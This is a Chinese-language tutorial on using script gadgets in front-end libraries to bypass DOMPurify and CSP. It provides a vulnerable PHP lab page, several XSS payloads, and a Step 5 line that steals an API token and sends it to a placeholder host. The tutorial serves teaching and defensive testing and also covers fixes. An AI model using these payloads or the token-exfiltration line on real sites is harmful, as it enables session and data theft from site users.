Script Gadgets 绕过
========================================

本节导学
----------------------------------------
- 学完能做到：目标用了 DOMPurify 一类 HTML 净化器、甚至配了 CSP 时，靠页面里已经加载的前端库把"看起来无害的标记"变成代码执行。
- 前置知识：HTML 净化与白名单（见 ``xss/mitigation``）、DOM 型 XSS 的源与汇（见 ``xss/source``、``xss/sink``）。
- 在真实工作中的位置：现代站点普遍上净化器，直接贴 ``<script>`` 早已无效。能识别"库 + 数据属性"这种组合，是把"已被过滤"重新变成"可利用"的主要手段。

原理
----------------------------------------
净化器只检查你提交的那段 HTML，它不认识页面里已经加载的 JS 库。
而很多库会在启动时扫描整个 DOM，把 ``data-*`` 属性、``ng-*`` 指令、模板字符串当作配置去执行。
你提交的是数据，库自己把它当成了代码。

类比：大楼的安检只查你带的行李，不查楼里本来就有的设备。你把一张写满指令的纸条塞进楼里那台"见字就执行"的复印机，复印机会替你把事办了。复印机就是那个库。

因果链：

1. 站点把用户输入交给净化器，净化器按白名单保留安全标签与属性。
2. 保留下来的 ``data-*`` 属性、``href``、``id`` 进入了 DOM。
3. 页面里的库在初始化或事件触发时扫描 DOM，把某些属性解释为"要执行的模板或回调"。
4. 于是绕过了净化器：它检查的是一段"不含脚本的 HTML"，库执行的是一条"合法配置"。

一句话判据：净化器保证"这段 HTML 本身没有脚本"，不保证"这段 HTML 交给页面里的库之后没有脚本"。这类攻击叫代码复用（Code Reuse），与二进制里的 gadget 同源。

分类与判断
----------------------------------------
按被借用的库分四类，判据是"页面加载了哪个库、版本是多少"：

- jQuery 系：``jquery`` 与 ``jquery.mobile`` 的 ``data-role``、``data-url`` 一类属性会在初始化时被解析。
- AngularJS：``ng-app``、``ng-init``、``ng-bind-html`` 参与模板编译，模板里可以带表达式。
- 组件框架：Bootstrap 的 ``data-toggle``、Vue 与 React 的自定义属性，需要在特定挂载点才生效。
- 模板与工具库：``knockout`` 的 ``data-bind``、``handlebars`` 预编译模板、``marked`` 一类渲染器。

按触发方式分两类：页面加载时自动初始化（无需交互，最理想），或需要一次用户交互（点击、滚动）。

前置知识速查
----------------------------------------
净化器在做什么，用一段代码看清它的边界：

::

    var clean = DOMPurify.sanitize('<div data-role=popup>x</div>');
    // 结果里 data-role 仍然保留：净化器不判断它的语义

库的自动初始化，是这类攻击的前提：

::

    // jquery.mobile 在 DOM ready 后扫描 [data-role]
    $(document).on('pagecreate', function(){ /* 解析 data-role */ });

环境准备
----------------------------------------
复现原始案例需要一个"净化后再写回"的页面，加三个脚本：

::

    docker run -d --name gadget-lab -p PORT:80 php:8-apache
    # 站点根目录放 purify.js、jquery.js、jquery.mobile.js 与下面的 index.php

::

    <?php
    $msg = $_GET['message'];
    $msg = str_replace("\n", "", $msg);
    $msg = base64_encode($msg);
    ?>
    <!DOCTYPE html>
    <html><head>
      <meta charset="UTF-8">
      <script src="purify.js"></script>
      <script src="jquery.js"></script>
      <script src="jquery.mobile.js"></script>
    </head><body>
      <script>
      var d = atob('<?php echo $msg; ?>');
      var cleanvar = DOMPurify.sanitize(d);
      document.write(cleanvar);
      </script>
    </body></html>

分步实操
----------------------------------------
Step 1：确认净化器与写回方式
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先看页面用的是哪个净化器、结果怎么进 DOM。

::

    view-source:http://TARGET/?message=test
    应看到：净化器脚本文件名、以及 document.write 或 innerHTML 的调用位置

怎么判读：``document.write`` 会把字符串重新解析成 HTML，属性全部保留；``innerHTML`` 会保留属性但不执行 ``<script>``；``textContent`` 则彻底安全。前者最容易利用。

Step 2：清点页面已加载的库
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：列出所有第三方脚本与版本，这决定你能借谁。

::

    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <script src="https://code.jquery.com/mobile/1.4.5/jquery.mobile-1.4.5.min.js"></script>
    应看到：DevTools 的 Sources 或 Network 面板里能列出全部脚本与版本号

怎么判读：库在、版本已知，就去查它的 data 属性解析规则。库已被移除或改成严格模式时，这条路不通，换下一个候选。

Step 3：构造注释断裂 payload
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用一段"看起来是注释"的结构骗过净化器的属性解析，让库把后面的内容当配置读。

::

    <div data-role=popup id='-->
    &lt;script&gt;alert(1)&lt;/script&gt;'>
    </div>

应看到：净化器认为 ``id`` 的值是 ``-->` 加一段被实体编码的文本，原样保留；写回文档后，``jquery.mobile`` 解析 ``data-role=popup`` 时按 HTML 片段处理 ``id``，那个注释结束符提前闭合了上下文，``<script>`` 于是变成真实节点并执行。

怎么判读：弹窗即成立。看不到弹窗时，先确认 ``data-role`` 是否被净化器删掉（在运行时 DOM 里查），再看库版本是否仍支持该解析。

Step 4：按净化白名单挑属性
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：不同净化器的保留清单不同，挑一个被保留又能触发行为的属性。

::

    <div data-role=button data-icon=alert(1)>x</div>
    <a href="javascript:alert(1)" data-ajax="false">x</a>
    <div ng-app ng-init="alert(1)">x</div>

应看到：命中时执行；没有反应说明该库不解析这个属性，或版本已修复。

Step 5：CSP 存在时的组合
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：净化器之外还有 CSP 时，gadget 的价值从"执行任意脚本"变成"借用已允许的脚本"。

::

    <div data-role=popup id='-->
    <img src=x onerror="fetch('/api/token').then(r=>r.text()).then(t=>
      new Image().src='http://OAST_DOMAIN/?t='+t)">
    '>
    </div>

应看到：CSP 允许内联事件属性时直接执行；只允许 nonce 脚本时，把 payload 换成调用库自身的接口完成数据外带。

验证与判读
----------------------------------------
成功判据：payload 通过净化后属性仍在（运行时 DOM 用开发者工具确认）；库确实解析了它（断点或 console 观察）；执行发生（弹窗或 OAST_DOMAIN 收到请求）。

失败时先查三件事：净化器是否删掉了关键属性（对比净化前后 DOM）；库是否真的加载并初始化（看控制台报错）；写回方式是不是 ``textContent``\ （那样任何属性都不会被解析）。

修复方向：升级库版本、删掉用不上的库、净化后改用 ``textContent``\ 、把 ``script-src`` 收到 nonce。只升级净化器通常不够——问题在库的语义，不在净化器的白名单。

常见坑
----------------------------------------
- 只测 ``<script>`` 就下结论"净化器有效"。净化器的强项正是拦脚本，弱点是属性。
- 忽略库版本。``jquery.mobile`` 的解析行为在不同版本里改过，文档要按目标版本查。
- 把 gadget 当成"永远可用"。没有对应库时这条路完全不通，不必硬试。
- 只改 payload 不看 DOM。判断依据是运行时 DOM 里属性是否还在，不是响应原文。
- 忘记录库与版本。报告里必须写明借用了哪个库的哪个行为，否则无法复现。

练习
----------------------------------------
1. 用 DOMPurify 净化一段含 ``data-*`` 属性的 HTML，列出哪些属性被保留。
2. 在本地复现原始案例，把 ``data-role=popup`` 换成另一个会被解析的属性，验证是否同样触发。
3. 给一个只加载了 jQuery（无 jQuery Mobile）的页面，判断 gadget 路线是否可行并说明理由。
4. 综合题：目标有 ``script-src 'nonce-xxx'`` 与 DOMPurify，页面加载了 AngularJS。设计一条不需要内联脚本的执行链，并写出每一步的判据。

小结
----------------------------------------
净化器只管"这段 HTML 有没有脚本"，库会把属性当配置执行；判类看加载了哪个库、版本多少，修复要连库一起清。

参考链接
----------------------------------------
- `Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets <https://www.usenix.org/conference/usenixsecurity17/technical-sessions/presentation/lekies>`_
- `PortSwigger: Abusing JavaScript frameworks to bypass XSS mitigations <https://portswigger.net/blog/abusing-javascript-frameworks-to-bypass-xss-mitigations>`_
- `DOMPurify <https://github.com/cure53/DOMPurify>`_
